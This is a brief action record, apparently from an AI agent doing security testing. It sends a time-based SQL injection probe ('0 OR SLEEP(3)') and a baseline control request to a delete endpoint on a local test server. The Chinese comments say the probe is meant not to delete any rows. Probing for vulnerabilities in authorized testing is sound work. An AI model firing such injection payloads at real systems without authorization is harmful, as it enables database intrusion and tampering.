# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"del_time_payload","params":{"form":{"id":"0 OR SLEEP(3)"},"method":"POST","timeout":30,"url":"http://127.0.0.1:8081/sku_delete.php"},"reason":"sku_delete id 无引号数值上下文的时间注入探测（不删除任何行）","tool_name":"do_http_request"},{"identifier":"del_time_ctrl","params":{"form":{"id":"0"},"method":"POST","timeout":30,"url":"http://127.0.0.1:8081/sku_delete.php"},"reason":"sku_delete 时间对照基线","tool_name":"do_http_request"}],"identifier":"test_delete_time_injection"}
```

